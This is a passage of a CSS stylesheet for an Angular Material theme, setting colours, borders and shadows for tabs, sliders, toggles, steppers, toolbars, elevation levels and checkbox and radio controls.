      background-color: #fff
    }

    .mat-drawer:not(.mat-drawer-side) {
      box-shadow: 0 8px 10px -5px rgba(0, 0, 0, .2), 0 16px 24px 2px rgba(0, 0, 0, .14), 0 6px 30px 5px rgba(0, 0, 0, .12)
    }

    .mat-drawer-side {
      border-right: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-drawer-side.mat-drawer-end,
    [dir=rtl] .mat-drawer-side {
      border-left: 1px solid rgba(0, 0, 0, .12);
      border-right: none
    }

    [dir=rtl] .mat-drawer-side.mat-drawer-end {
      border-left: none;
      border-right: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-drawer-backdrop.mat-drawer-shown {
      background-color: rgba(0, 0, 0, .6)
    }

    .mat-slide-toggle.mat-checked .mat-slide-toggle-thumb {
      background-color: #afc6ff
    }

    .mat-slide-toggle.mat-checked .mat-slide-toggle-bar {
      background-color: rgba(175, 198, 255, .54)
    }

    .mat-slide-toggle.mat-checked .mat-ripple-element {
      background-color: #afc6ff
    }

    .mat-slide-toggle.mat-primary.mat-checked .mat-slide-toggle-thumb {
      background-color: #084192
    }

    .mat-slide-toggle.mat-primary.mat-checked .mat-slide-toggle-bar {
      background-color: rgba(8, 65, 146, .54)
    }

    .mat-slide-toggle.mat-primary.mat-checked .mat-ripple-element {
      background-color: #084192
    }

    .mat-slide-toggle.mat-warn.mat-checked .mat-slide-toggle-thumb {
      background-color: #f44336
    }

    .mat-slide-toggle.mat-warn.mat-checked .mat-slide-toggle-bar {
      background-color: rgba(244, 67, 54, .54)
    }

    .mat-slide-toggle.mat-warn.mat-checked .mat-ripple-element {
      background-color: #f44336
    }

    .mat-slide-toggle:not(.mat-checked) .mat-ripple-element {
      background-color: #000
    }

    .mat-slide-toggle-thumb {
      box-shadow: 0 2px 1px -1px rgba(0, 0, 0, .2), 0 1px 1px 0 rgba(0, 0, 0, .14), 0 1px 3px 0 rgba(0, 0, 0, .12);
      background-color: #fafafa
    }

    .mat-slide-toggle-bar {
      background-color: rgba(0, 0, 0, .38)
    }

    .mat-slider-track-background {
      background-color: rgba(0, 0, 0, .26)
    }

    .mat-primary .mat-slider-thumb,
    .mat-primary .mat-slider-thumb-label,
    .mat-primary .mat-slider-track-fill {
      background-color: #084192
    }

    .mat-primary .mat-slider-thumb-label-text {
      color: #fff
    }

    .mat-accent .mat-slider-thumb,
    .mat-accent .mat-slider-thumb-label,
    .mat-accent .mat-slider-track-fill {
      background-color: #afc6ff
    }

    .mat-accent .mat-slider-thumb-label-text {
      color: #000
    }

    .mat-warn .mat-slider-thumb,
    .mat-warn .mat-slider-thumb-label,
    .mat-warn .mat-slider-track-fill {
      background-color: #f44336
    }

    .mat-warn .mat-slider-thumb-label-text {
      color: #fff
    }

    .mat-slider-focus-ring {
      background-color: rgba(175, 198, 255, .2)
    }

    .cdk-focused .mat-slider-track-background,
    .mat-slider:hover .mat-slider-track-background {
      background-color: rgba(0, 0, 0, .38)
    }

    .mat-slider-disabled .mat-slider-thumb,
    .mat-slider-disabled .mat-slider-track-background,
    .mat-slider-disabled .mat-slider-track-fill,
    .mat-slider-disabled:hover .mat-slider-track-background {
      background-color: rgba(0, 0, 0, .26)
    }

    .mat-slider-min-value .mat-slider-focus-ring {
      background-color: rgba(0, 0, 0, .12)
    }

    .mat-slider-min-value.mat-slider-thumb-label-showing .mat-slider-thumb,
    .mat-slider-min-value.mat-slider-thumb-label-showing .mat-slider-thumb-label {
      background-color: rgba(0, 0, 0, .87)
    }

    .mat-slider-min-value.mat-slider-thumb-label-showing.cdk-focused .mat-slider-thumb,
    .mat-slider-min-value.mat-slider-thumb-label-showing.cdk-focused .mat-slider-thumb-label {
      background-color: rgba(0, 0, 0, .26)
    }

    .mat-slider-min-value:not(.mat-slider-thumb-label-showing) .mat-slider-thumb {
      border-color: rgba(0, 0, 0, .26);
      background-color: transparent
    }

    .mat-slider-min-value:not(.mat-slider-thumb-label-showing).cdk-focused .mat-slider-thumb,
    .mat-slider-min-value:not(.mat-slider-thumb-label-showing):hover .mat-slider-thumb {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-slider-min-value:not(.mat-slider-thumb-label-showing).cdk-focused.mat-slider-disabled .mat-slider-thumb,
    .mat-slider-min-value:not(.mat-slider-thumb-label-showing):hover.mat-slider-disabled .mat-slider-thumb {
      border-color: rgba(0, 0, 0, .26)
    }

    .mat-slider-has-ticks .mat-slider-wrapper::after {
      border-color: rgba(0, 0, 0, .7)
    }

    .mat-slider-horizontal .mat-slider-ticks {
      background-image: repeating-linear-gradient(to right, rgba(0, 0, 0, .7), rgba(0, 0, 0, .7) 2px, transparent 0, transparent);
      background-image: -moz-repeating-linear-gradient(.0001deg, rgba(0, 0, 0, .7), rgba(0, 0, 0, .7) 2px, transparent 0, transparent)
    }

    .mat-slider-vertical .mat-slider-ticks {
      background-image: repeating-linear-gradient(to bottom, rgba(0, 0, 0, .7), rgba(0, 0, 0, .7) 2px, transparent 0, transparent)
    }

    .mat-step-header.cdk-keyboard-focused,
    .mat-step-header.cdk-program-focused,
    .mat-step-header:hover {
      background-color: rgba(0, 0, 0, .04)
    }

    @media (hover:none) {
      .mat-step-header:hover {
        background: 0 0
      }
    }

    .mat-step-header .mat-step-label,
    .mat-step-header .mat-step-optional {
      color: rgba(0, 0, 0, .54)
    }

    .mat-step-header .mat-step-icon {
      background-color: rgba(0, 0, 0, .54);
      color: #fff
    }

    .mat-step-header .mat-step-icon-selected,
    .mat-step-header .mat-step-icon-state-done,
    .mat-step-header .mat-step-icon-state-edit {
      background-color: #084192;
      color: #fff
    }

    .mat-step-header .mat-step-icon-state-error {
      background-color: transparent;
      color: #f44336
    }

    .mat-step-header .mat-step-label.mat-step-label-active {
      color: rgba(0, 0, 0, .87)
    }

    .mat-step-header .mat-step-label.mat-step-label-error {
      color: #f44336
    }

    .mat-stepper-horizontal,
    .mat-stepper-vertical {
      background-color: #fff
    }

    .mat-stepper-vertical-line::before {
      border-left-color: rgba(0, 0, 0, .12)
    }

    .mat-horizontal-stepper-header::after,
    .mat-horizontal-stepper-header::before,
    .mat-stepper-horizontal-line {
      border-top-color: rgba(0, 0, 0, .12)
    }

    .mat-sort-header-arrow {
      color: #757575
    }

    .mat-tab-header,
    .mat-tab-nav-bar {
      border-bottom: 1px solid rgba(0, 0, 0, .12)
    }

    .mat-tab-group-inverted-header .mat-tab-header,
    .mat-tab-group-inverted-header .mat-tab-nav-bar {
      border-top: 1px solid rgba(0, 0, 0, .12);
      border-bottom: none
    }

    .mat-tab-label,
    .mat-tab-link {
      color: rgba(0, 0, 0, .87)
    }

    .mat-tab-label.mat-tab-disabled,
    .mat-tab-link.mat-tab-disabled {
      color: rgba(0, 0, 0, .38)
    }

    .mat-tab-header-pagination-chevron {
      border-color: rgba(0, 0, 0, .87)
    }

    .mat-tab-header-pagination-disabled .mat-tab-header-pagination-chevron {
      border-color: rgba(0, 0, 0, .38)
    }

    .mat-tab-group[class*=mat-background-] .mat-tab-header,
    .mat-tab-nav-bar[class*=mat-background-] {
      border-bottom: none;
      border-top: none
    }

    .mat-tab-group.mat-primary .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-primary .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-primary .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-primary .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-primary .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-primary .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-primary .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-primary .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled) {
      background-color: rgba(175, 198, 255, .3)
    }

    .mat-tab-group.mat-primary .mat-ink-bar,
    .mat-tab-nav-bar.mat-primary .mat-ink-bar {
      background-color: #084192
    }

    .mat-tab-group.mat-primary.mat-background-primary .mat-ink-bar,
    .mat-tab-nav-bar.mat-primary.mat-background-primary .mat-ink-bar {
      background-color: #fff
    }

    .mat-tab-group.mat-accent .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-accent .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-accent .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-accent .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-accent .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-accent .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-accent .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-accent .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled) {
      background-color: rgba(8, 65, 146, .3)
    }

    .mat-tab-group.mat-accent .mat-ink-bar,
    .mat-tab-nav-bar.mat-accent .mat-ink-bar {
      background-color: #afc6ff
    }

    .mat-tab-group.mat-accent.mat-background-accent .mat-ink-bar,
    .mat-tab-nav-bar.mat-accent.mat-background-accent .mat-ink-bar {
      background-color: #000
    }

    .mat-tab-group.mat-warn .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-warn .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-warn .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-warn .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-warn .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-warn .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-warn .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-warn .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled) {
      background-color: rgba(255, 205, 210, .3)
    }

    .mat-tab-group.mat-warn .mat-ink-bar,
    .mat-tab-nav-bar.mat-warn .mat-ink-bar {
      background-color: #f44336
    }

    .mat-tab-group.mat-warn.mat-background-warn .mat-ink-bar,
    .mat-tab-nav-bar.mat-warn.mat-background-warn .mat-ink-bar {
      background-color: #fff
    }

    .mat-tab-group.mat-background-primary .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-primary .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-primary .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-primary .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-primary .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-primary .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-primary .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-primary .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled) {
      background-color: rgba(175, 198, 255, .3)
    }

    .mat-tab-group.mat-background-primary .mat-tab-header,
    .mat-tab-group.mat-background-primary .mat-tab-links,
    .mat-tab-nav-bar.mat-background-primary .mat-tab-header,
    .mat-tab-nav-bar.mat-background-primary .mat-tab-links {
      background-color: #084192
    }

    .mat-tab-group.mat-background-primary .mat-tab-label,
    .mat-tab-group.mat-background-primary .mat-tab-link,
    .mat-tab-nav-bar.mat-background-primary .mat-tab-label,
    .mat-tab-nav-bar.mat-background-primary .mat-tab-link {
      color: #fff
    }

    .mat-tab-group.mat-background-primary .mat-tab-label.mat-tab-disabled,
    .mat-tab-group.mat-background-primary .mat-tab-link.mat-tab-disabled,
    .mat-tab-nav-bar.mat-background-primary .mat-tab-label.mat-tab-disabled,
    .mat-tab-nav-bar.mat-background-primary .mat-tab-link.mat-tab-disabled {
      color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-primary .mat-tab-header-pagination-chevron,
    .mat-tab-nav-bar.mat-background-primary .mat-tab-header-pagination-chevron {
      border-color: #fff
    }

    .mat-tab-group.mat-background-primary .mat-tab-header-pagination-disabled .mat-tab-header-pagination-chevron,
    .mat-tab-nav-bar.mat-background-primary .mat-tab-header-pagination-disabled .mat-tab-header-pagination-chevron {
      border-color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-primary .mat-ripple-element,
    .mat-tab-nav-bar.mat-background-primary .mat-ripple-element {
      background-color: rgba(255, 255, 255, .12)
    }

    .mat-tab-group.mat-background-accent .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-accent .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-accent .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-accent .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-accent .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-accent .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-accent .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-accent .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled) {
      background-color: rgba(8, 65, 146, .3)
    }

    .mat-tab-group.mat-background-accent .mat-tab-header,
    .mat-tab-group.mat-background-accent .mat-tab-links,
    .mat-tab-nav-bar.mat-background-accent .mat-tab-header,
    .mat-tab-nav-bar.mat-background-accent .mat-tab-links {
      background-color: #afc6ff
    }

    .mat-tab-group.mat-background-accent .mat-tab-label,
    .mat-tab-group.mat-background-accent .mat-tab-link,
    .mat-tab-nav-bar.mat-background-accent .mat-tab-label,
    .mat-tab-nav-bar.mat-background-accent .mat-tab-link {
      color: #000
    }

    .mat-tab-group.mat-background-accent .mat-tab-label.mat-tab-disabled,
    .mat-tab-group.mat-background-accent .mat-tab-link.mat-tab-disabled,
    .mat-tab-nav-bar.mat-background-accent .mat-tab-label.mat-tab-disabled,
    .mat-tab-nav-bar.mat-background-accent .mat-tab-link.mat-tab-disabled {
      color: rgba(0, 0, 0, .4)
    }

    .mat-tab-group.mat-background-accent .mat-tab-header-pagination-chevron,
    .mat-tab-nav-bar.mat-background-accent .mat-tab-header-pagination-chevron {
      border-color: #000
    }

    .mat-tab-group.mat-background-accent .mat-tab-header-pagination-disabled .mat-tab-header-pagination-chevron,
    .mat-tab-nav-bar.mat-background-accent .mat-tab-header-pagination-disabled .mat-tab-header-pagination-chevron {
      border-color: rgba(0, 0, 0, .4)
    }

    .mat-tab-group.mat-background-accent .mat-ripple-element,
    .mat-tab-nav-bar.mat-background-accent .mat-ripple-element {
      background-color: rgba(0, 0, 0, .12)
    }

    .mat-tab-group.mat-background-warn .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-warn .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-warn .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-group.mat-background-warn .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-warn .mat-tab-label.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-warn .mat-tab-label.cdk-program-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-warn .mat-tab-link.cdk-keyboard-focused:not(.mat-tab-disabled),
    .mat-tab-nav-bar.mat-background-warn .mat-tab-link.cdk-program-focused:not(.mat-tab-disabled) {
      background-color: rgba(255, 205, 210, .3)
    }

    .mat-tab-group.mat-background-warn .mat-tab-header,
    .mat-tab-group.mat-background-warn .mat-tab-links,
    .mat-tab-nav-bar.mat-background-warn .mat-tab-header,
    .mat-tab-nav-bar.mat-background-warn .mat-tab-links {
      background-color: #f44336
    }

    .mat-tab-group.mat-background-warn .mat-tab-label,
    .mat-tab-group.mat-background-warn .mat-tab-link,
    .mat-tab-nav-bar.mat-background-warn .mat-tab-label,
    .mat-tab-nav-bar.mat-background-warn .mat-tab-link {
      color: #fff
    }

    .mat-tab-group.mat-background-warn .mat-tab-label.mat-tab-disabled,
    .mat-tab-group.mat-background-warn .mat-tab-link.mat-tab-disabled,
    .mat-tab-nav-bar.mat-background-warn .mat-tab-label.mat-tab-disabled,
    .mat-tab-nav-bar.mat-background-warn .mat-tab-link.mat-tab-disabled {
      color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-warn .mat-tab-header-pagination-chevron,
    .mat-tab-nav-bar.mat-background-warn .mat-tab-header-pagination-chevron {
      border-color: #fff
    }

    .mat-tab-group.mat-background-warn .mat-tab-header-pagination-disabled .mat-tab-header-pagination-chevron,
    .mat-tab-nav-bar.mat-background-warn .mat-tab-header-pagination-disabled .mat-tab-header-pagination-chevron {
      border-color: rgba(255, 255, 255, .4)
    }

    .mat-tab-group.mat-background-warn .mat-ripple-element,
    .mat-tab-nav-bar.mat-background-warn .mat-ripple-element {
      background-color: rgba(255, 255, 255, .12)
    }

    .mat-toolbar {
      background: #f5f5f5;
      color: rgba(0, 0, 0, .87)
    }

    .mat-toolbar.mat-primary {
      background: #084192;
      color: #fff
    }

    .mat-toolbar.mat-accent {
      background: #afc6ff;
      color: #000
    }

    .mat-toolbar.mat-warn {
      background: #f44336;
      color: #fff
    }

    .mat-toolbar .mat-focused .mat-form-field-ripple,
    .mat-toolbar .mat-form-field-ripple,
    .mat-toolbar .mat-form-field-underline {
      background-color: currentColor
    }

    .mat-toolbar .mat-focused .mat-form-field-label,
    .mat-toolbar .mat-form-field-label,
    .mat-toolbar .mat-form-field.mat-focused .mat-select-arrow,
    .mat-toolbar .mat-select-arrow,
    .mat-toolbar .mat-select-value {
      color: inherit
    }

    .mat-toolbar .mat-input-element {
      caret-color: currentColor
    }

    .mat-tooltip {
      background: rgba(97, 97, 97, .9)
    }

    .mat-tree {
      font-family: Lato;
      background: #fff
    }

    .mat-nested-tree-node,
    .mat-tree-node {
      font-weight: 400;
      font-size: 14px;
      color: rgba(0, 0, 0, .87)
    }

    .mat-snack-bar-container {
      color: rgba(255, 255, 255, .7);
      background: #323232;
      box-shadow: 0 3px 5px -1px rgba(0, 0, 0, .2), 0 6px 10px 0 rgba(0, 0, 0, .14), 0 1px 18px 0 rgba(0, 0, 0, .12)
    }

    .mat-simple-snackbar-action {
      color: #afc6ff
    }

    .mat-ripple-element {
      background-color: rgba(0, 0, 0, .1)
    }

    .mat-option {
      color: rgba(0, 0, 0, .87)
    }

    .mat-option.mat-selected:not(.mat-option-multiple):not(.mat-option-disabled),
    .mat-option:focus:not(.mat-option-disabled),
    .mat-option:hover:not(.mat-option-disabled) {
      background: rgba(0, 0, 0, .04)
    }

    .mat-option.mat-active {
      background: rgba(0, 0, 0, .04);
      color: rgba(0, 0, 0, .87)
    }

    .mat-option.mat-option-disabled {
      color: rgba(0, 0, 0, .38)
    }

    .mat-primary .mat-option.mat-selected:not(.mat-option-disabled) {
      color: #084192
    }

    .mat-accent .mat-option.mat-selected:not(.mat-option-disabled) {
      color: #afc6ff
    }

    .mat-warn .mat-option.mat-selected:not(.mat-option-disabled) {
      color: #f44336
    }

    .mat-optgroup-label {
      color: rgba(0, 0, 0, .54)
    }

    .mat-optgroup-disabled .mat-optgroup-label {
      color: rgba(0, 0, 0, .38)
    }

    .mat-pseudo-checkbox {
      color: rgba(0, 0, 0, .54)
    }

    .mat-pseudo-checkbox::after {
      color: #fafafa
    }

    .mat-pseudo-checkbox-disabled {
      color: #b0b0b0
    }

    .mat-accent .mat-pseudo-checkbox-checked,
    .mat-accent .mat-pseudo-checkbox-indeterminate,
    .mat-pseudo-checkbox-checked,
    .mat-pseudo-checkbox-indeterminate {
      background: #afc6ff
    }

    .mat-primary .mat-pseudo-checkbox-checked,
    .mat-primary .mat-pseudo-checkbox-indeterminate {
      background: #084192
    }

    .mat-warn .mat-pseudo-checkbox-checked,
    .mat-warn .mat-pseudo-checkbox-indeterminate {
      background: #f44336
    }

    .mat-pseudo-checkbox-checked.mat-pseudo-checkbox-disabled,
    .mat-pseudo-checkbox-indeterminate.mat-pseudo-checkbox-disabled {
      background: #b0b0b0
    }

    .mat-elevation-z0 {
      box-shadow: 0 0 0 0 rgba(0, 0, 0, .2), 0 0 0 0 rgba(0, 0, 0, .14), 0 0 0 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z1 {
      box-shadow: 0 2px 1px -1px rgba(0, 0, 0, .2), 0 1px 1px 0 rgba(0, 0, 0, .14), 0 1px 3px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z2 {
      box-shadow: 0 3px 1px -2px rgba(0, 0, 0, .2), 0 2px 2px 0 rgba(0, 0, 0, .14), 0 1px 5px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z3 {
      box-shadow: 0 3px 3px -2px rgba(0, 0, 0, .2), 0 3px 4px 0 rgba(0, 0, 0, .14), 0 1px 8px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z4 {
      box-shadow: 0 2px 4px -1px rgba(0, 0, 0, .2), 0 4px 5px 0 rgba(0, 0, 0, .14), 0 1px 10px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z5 {
      box-shadow: 0 3px 5px -1px rgba(0, 0, 0, .2), 0 5px 8px 0 rgba(0, 0, 0, .14), 0 1px 14px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z6 {
      box-shadow: 0 3px 5px -1px rgba(0, 0, 0, .2), 0 6px 10px 0 rgba(0, 0, 0, .14), 0 1px 18px 0 rgba(0, 0, 0, .12)
    }

    .mat-elevation-z7 {
      box-shadow: 0 4px 5px -2px rgba(0, 0, 0, .2), 0 7px 10px 1px rgba(0, 0, 0, .14), 0 2px 16px 1px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z8 {
      box-shadow: 0 5px 5px -3px rgba(0, 0, 0, .2), 0 8px 10px 1px rgba(0, 0, 0, .14), 0 3px 14px 2px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z9 {
      box-shadow: 0 5px 6px -3px rgba(0, 0, 0, .2), 0 9px 12px 1px rgba(0, 0, 0, .14), 0 3px 16px 2px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z10 {
      box-shadow: 0 6px 6px -3px rgba(0, 0, 0, .2), 0 10px 14px 1px rgba(0, 0, 0, .14), 0 4px 18px 3px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z11 {
      box-shadow: 0 6px 7px -4px rgba(0, 0, 0, .2), 0 11px 15px 1px rgba(0, 0, 0, .14), 0 4px 20px 3px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z12 {
      box-shadow: 0 7px 8px -4px rgba(0, 0, 0, .2), 0 12px 17px 2px rgba(0, 0, 0, .14), 0 5px 22px 4px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z13 {
      box-shadow: 0 7px 8px -4px rgba(0, 0, 0, .2), 0 13px 19px 2px rgba(0, 0, 0, .14), 0 5px 24px 4px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z14 {
      box-shadow: 0 7px 9px -4px rgba(0, 0, 0, .2), 0 14px 21px 2px rgba(0, 0, 0, .14), 0 5px 26px 4px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z15 {
      box-shadow: 0 8px 9px -5px rgba(0, 0, 0, .2), 0 15px 22px 2px rgba(0, 0, 0, .14), 0 6px 28px 5px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z16 {
      box-shadow: 0 8px 10px -5px rgba(0, 0, 0, .2), 0 16px 24px 2px rgba(0, 0, 0, .14), 0 6px 30px 5px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z17 {
      box-shadow: 0 8px 11px -5px rgba(0, 0, 0, .2), 0 17px 26px 2px rgba(0, 0, 0, .14), 0 6px 32px 5px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z18 {
      box-shadow: 0 9px 11px -5px rgba(0, 0, 0, .2), 0 18px 28px 2px rgba(0, 0, 0, .14), 0 7px 34px 6px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z19 {
      box-shadow: 0 9px 12px -6px rgba(0, 0, 0, .2), 0 19px 29px 2px rgba(0, 0, 0, .14), 0 7px 36px 6px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z20 {
      box-shadow: 0 10px 13px -6px rgba(0, 0, 0, .2), 0 20px 31px 3px rgba(0, 0, 0, .14), 0 8px 38px 7px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z21 {
      box-shadow: 0 10px 13px -6px rgba(0, 0, 0, .2), 0 21px 33px 3px rgba(0, 0, 0, .14), 0 8px 40px 7px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z22 {
      box-shadow: 0 10px 14px -6px rgba(0, 0, 0, .2), 0 22px 35px 3px rgba(0, 0, 0, .14), 0 8px 42px 7px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z23 {
      box-shadow: 0 11px 14px -7px rgba(0, 0, 0, .2), 0 23px 36px 3px rgba(0, 0, 0, .14), 0 9px 44px 8px rgba(0, 0, 0, .12)
    }

    .mat-elevation-z24 {
      box-shadow: 0 11px 15px -7px rgba(0, 0, 0, .2), 0 24px 38px 3px rgba(0, 0, 0, .14), 0 9px 46px 8px rgba(0, 0, 0, .12)
    }

    .mat-app-background {
      background-color: #fafafa;
      color: rgba(0, 0, 0, .87)
    }

    .mat-theme-loaded-marker {
      display: none
    }

    mat-checkbox,
    mat-radio-button {
      display: block
    }

    mat-checkbox.mat-radio-button,
    mat-radio-button.mat-radio-button {
      display: block;
      margin-bottom: 10px
    }

    mat-checkbox.checkbox-inline,
    mat-checkbox.radio-inline,
    mat-radio-button.checkbox-inline,
    mat-radio-button.radio-inline {
      display: inline-block
    }

    mat-checkbox.checkbox-inline:first-child,
    mat-checkbox.radio-inline:first-child,
    mat-radio-button.checkbox-inline:first-child,
    mat-radio-button.radio-inline:first-child {
      padding-left: 0
    }

    mat-checkbox .mat-checkbox-label,
    mat-checkbox .mat-radio-label,
    mat-radio-button .mat-checkbox-label,
    mat-radio-button .mat-radio-label {
      color: #4a4a4a;
      font-size: 14px;
      font-weight: 400;
      letter-spacing: 1.5px;
      line-height: normal;
      padding-left: 0;
      text-align: left
    }

    mat-checkbox .mat-checkbox-inner-container,
    mat-checkbox .mat-radio-container,
    mat-checkbox .mat-radio-inner-circle,
    mat-checkbox .mat-radio-outer-circle,
    mat-radio-button .mat-checkbox-inner-container,
    mat-radio-button .mat-radio-container,
    mat-radio-button .mat-radio-inner-circle,
    mat-radio-button .mat-radio-outer-circle {
      height: 12px;
      width: 12px
    }

    mat-checkbox .mat-radio-outer-circle,
    mat-radio-button .mat-radio-outer-circle {
      border-width: 1px
    }

    mat-checkbox .mat-checkbox-background,
    mat-checkbox .mat-checkbox-frame,
    mat-checkbox .mat-radio-background,
    mat-checkbox .mat-radio-frame,
    mat-radio-button .mat-checkbox-background,
    mat-radio-button .mat-checkbox-frame,
    mat-radio-button .mat-radio-background,
    mat-radio-button .mat-radio-frame {
      border-radius: 4px;
      border-width: 1px
    }

    mat-checkbox.mat-checkbox-checked.mat-accent .mat-checkbox-background,
    mat-checkbox.mat-checkbox-checked.mat-accent .mat-radio-inner-circle,
    mat-checkbox.mat-checkbox-indeterminate.mat-accent .mat-checkbox-background,
    mat-checkbox.mat-checkbox-indeterminate.mat-accent .mat-radio-inner-circle,
    mat-checkbox.mat-radio-checked.mat-accent .mat-checkbox-background,
    mat-checkbox.mat-radio-checked.mat-accent .mat-radio-inner-circle,
    mat-checkbox.mat-radio-indeterminate.mat-accent .mat-checkbox-background,
    mat-checkbox.mat-radio-indeterminate.mat-accent .mat-radio-inner-circle,
    mat-radio-button.mat-checkbox-checked.mat-accent .mat-checkbox-background,
    mat-radio-button.mat-checkbox-checked.mat-accent .mat-radio-inner-circle,
    mat-radio-button.mat-checkbox-indeterminate.mat-accent .mat-checkbox-background,
    mat-radio-button.mat-checkbox-indeterminate.mat-accent .mat-radio-inner-circle,
    mat-radio-button.mat-radio-checked.mat-accent .mat-checkbox-background,
    mat-radio-button.mat-radio-checked.mat-accent .mat-radio-inner-circle,
    mat-radio-button.mat-radio-indeterminate.mat-accent .mat-checkbox-background,
    mat-radio-button.mat-radio-indeterminate.mat-accent .mat-radio-inner-circle {
      background-color: #0f5cac
    }

    mat-checkbox.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-checkbox-indeterminate.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-radio-checked.mat-accent .mat-radio-outer-circle,
    mat-checkbox.mat-radio-indeterminate.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-checkbox-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-checkbox-indeterminate.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-radio-checked.mat-accent .mat-radio-outer-circle,
    mat-radio-button.mat-radio-indeterminate.mat-accent .mat-radio-outer-circle {
      border-color: #0f5cac !important
    }

    mat-checkbox.mat-checkbox-disabled.mat-checkbox-checked.mat-accent .mat-checkbox-background,
    mat-checkbox.mat-checkbox-disabled.mat-checkbox-checked.mat-accent .mat-radio-inner-circle,
